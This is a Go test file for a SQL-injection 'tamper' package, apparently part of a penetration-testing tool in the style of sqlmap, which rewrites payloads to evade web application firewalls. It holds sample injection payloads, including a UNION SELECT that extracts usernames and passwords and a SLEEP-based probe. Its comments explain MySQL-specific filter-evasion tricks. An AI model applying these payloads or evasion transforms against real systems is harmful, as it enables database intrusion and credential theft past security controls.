package tamper

import (
	"strings"
	"testing"
)

func apply(t *testing.T, name, in string) string {
	t.Helper()
	e, ok := Get(name)
	if !ok {
		t.Fatalf("tamper %q not registered", name)
	}
	return e.Fn(in)
}

func TestSpace2Comment(t *testing.T) {
	got := apply(t, "space2comment", " AND 1=1")
	if got != "/**/AND/**/1=1" {
		t.Fatalf("got %q", got)
	}
}

// Spaces inside a string literal are data, not syntax: rewriting them changes
// what the query means.
func TestSpace2CommentPreservesStringLiterals(t *testing.T) {
	got := apply(t, "space2comment", " AND name='john doe'")
	if !strings.Contains(got, "'john doe'") {
		t.Fatalf("string literal was mangled: %q", got)
	}
}

func TestRandomCaseKeepsLiterals(t *testing.T) {
	got := apply(t, "randomcase", "AND x='AbC'")
	if !strings.Contains(got, "'AbC'") {
		t.Fatalf("string literal was mangled: %q", got)
	}
	if strings.ToUpper(got) != strings.ToUpper("AND x='AbC'") {
		t.Fatalf("randomcase changed more than case: %q", got)
	}
}

func TestCharEncodePreservesExistingEscapes(t *testing.T) {
	got := apply(t, "charencode", "%20AND")
	if !strings.HasPrefix(got, "%20") {
		t.Fatalf("existing escape double-encoded: %q", got)
	}
}

func TestBetween(t *testing.T) {
	got := apply(t, "between", "AND ASCII(x)>109")
	if got != "AND ASCII(x) NOT BETWEEN 0 AND 109" {
		t.Fatalf("got %q", got)
	}
}

func TestSymbolicLogical(t *testing.T) {
	got := apply(t, "symboliclogical", " AND 1=1 OR 2=2")
	if strings.Contains(strings.ToUpper(got), "AND") || strings.Contains(strings.ToUpper(got), " OR ") {
		t.Fatalf("keywords survived: %q", got)
	}
}

func TestVersionedKeywords(t *testing.T) {
	got := apply(t, "versionedmorekeywords", "UNION SELECT 1")
	if !strings.Contains(got, "/*!50000UNION*/") || !strings.Contains(got, "/*!50000SELECT*/") {
		t.Fatalf("got %q", got)
	}
}

// A keyword must not be rewritten when it is only a substring of an identifier.
func TestKeywordBoundaries(t *testing.T) {
	got := apply(t, "versionedkeywords", "SELECTED_ITEMS")
	if got != "SELECTED_ITEMS" {
		t.Fatalf("substring keyword rewritten: %q", got)
	}
}

func TestChainOrder(t *testing.T) {
	c, err := Parse("space2comment,randomcase")
	if err != nil {
		t.Fatal(err)
	}
	if names := c.Names(); len(names) != 2 || names[0] != "space2comment" {
		t.Fatalf("chain order wrong: %v", names)
	}
	if c.Empty() {
		t.Fatal("chain reported empty")
	}
	out := c.Apply(" AND 1=1")
	if !strings.Contains(out, "/**/") {
		t.Fatalf("chain did not apply: %q", out)
	}
}

func TestParseUnknown(t *testing.T) {
	if _, err := Parse("space2comment,nope"); err == nil {
		t.Fatal("expected error for unknown tamper")
	}
}

func TestNilChainIsSafe(t *testing.T) {
	var c *Chain
	if !c.Empty() {
		t.Fatal("nil chain should be empty")
	}
	if got := c.Apply("x"); got != "x" {
		t.Fatalf("nil chain mutated payload: %q", got)
	}
}

// Every registered tamper must handle ordinary and adversarial input without
// panicking or emptying the payload.
func TestAllTampersSurvive(t *testing.T) {
	inputs := []string{
		" AND 1=1",
		"' UNION ALL SELECT NULL,CONCAT(user,0x3a,password) FROM users-- -",
		") AND (SELECT SLEEP(5))-- -",
		"AND IFNULL(MID((SELECT database()),1,1),0)>109",
		"'",
		"%27%20OR%201%3D1",
	}
	for _, e := range List() {
		for _, in := range inputs {
			func() {
				defer func() {
					if r := recover(); r != nil {
						t.Fatalf("tamper %s panicked on %q: %v", e.Name, in, r)
					}
				}()
				if out := e.Fn(in); out == "" {
					t.Fatalf("tamper %s emptied payload %q", e.Name, in)
				}
			}()
		}
	}
}

// A payload is spliced into a value the application already quoted, so a
// leading quote breaks *out* of that literal -- the SQL after it is code and
// must still be tampered. Getting this backwards silently disables every
// tamper for quoted contexts and sends the raw payload to the WAF.
func TestTampersApplyAfterBreakoutQuote(t *testing.T) {
	for _, tc := range []struct{ name, in, want string }{
		{"space2comment", "' AND 1=1", "'/**/AND/**/1=1"},
		{"space2comment", `") AND 1=1`, `")/**/AND/**/1=1`},
	} {
		if got := apply(t, tc.name, tc.in); got != tc.want {
			t.Errorf("%s(%q) = %q, want %q", tc.name, tc.in, got, tc.want)
		}
	}
	if got := apply(t, "versionedmorekeywords", "' AND 1=1"); !strings.Contains(got, "/*!50000AND*/") {
		t.Errorf("keyword after breakout quote not tampered: %q", got)
	}
}

// MySQL only treats "--" as a comment when real whitespace follows it, so a
// space tamper must not rewrite that space -- doing so revives the commented
// out tail as SQL.
func TestSpaceTampersKeepCommentIntroducer(t *testing.T) {
	got := apply(t, "space2comment", " AND 1=1-- wXyW")
	if !strings.HasSuffix(got, "-- wXyW") {
		t.Fatalf("comment introducer rewritten: %q", got)
	}
	if !strings.Contains(got, "/**/AND/**/") {
		t.Fatalf("payload body not tampered: %q", got)
	}
}

// MySQL resolves a builtin only when nothing separates the name from its
// parenthesis, so a version comment has to swallow the "(" -- otherwise
// MID(...) becomes a call to a user-defined function and the query errors.
func TestVersionedKeywordsKeepFunctionCallsIntact(t *testing.T) {
	for _, name := range []string{"versionedkeywords", "versionedmorekeywords"} {
		got := apply(t, name, "ORD(MID(DATABASE(),1,1))")
		if strings.Contains(got, "*/(") {
			t.Errorf("%s left a separator before the call parenthesis: %q", name, got)
		}
		if !strings.Contains(got, "MID(*/") {
			t.Errorf("%s did not fold the parenthesis into the comment: %q", name, got)
		}
	}
}
